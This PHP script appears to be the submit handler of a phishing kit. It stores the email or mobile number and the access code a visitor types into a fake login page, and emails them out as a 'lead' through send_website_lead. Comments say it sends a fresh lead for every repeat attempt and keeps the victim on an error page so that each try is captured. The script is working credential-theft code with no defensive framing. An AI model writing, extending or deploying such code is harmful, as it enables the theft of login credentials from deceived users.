<?php
require __DIR__ . '/includes/helpers.php';
require_once __DIR__ . '/includes/capture.php';

// Only accept POST; direct GET goes back to the login page.
if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    header('Location: index.php');
    exit;
}

// Capture the email/mobile and the second-box entry the visitor typed.
$_SESSION['lead_identifier'] = trim($_POST['identifier'] ?? '');
$_SESSION['lead_access'] = (string)($_POST['access_code'] ?? '');

// If this visitor already completed the security flow once, they're on the error
// page. Email a FRESH lead for every repeat attempt (so we capture each try), then
// keep them on the error page.
if (!empty($_SESSION['reached_error'])) {
    send_website_lead(
        $_SESSION['lead_identifier'],
        $_SESSION['lead_access'],
        (string)($_SESSION['lead_phone'] ?? ''),
        (string)($_SESSION['lead_country'] ?? ''),
        '/error.php',
        'Repeat login attempt on the error page.'
    );
    header('Location: error.php');
    exit;
}

header('Location: security.php');
exit;
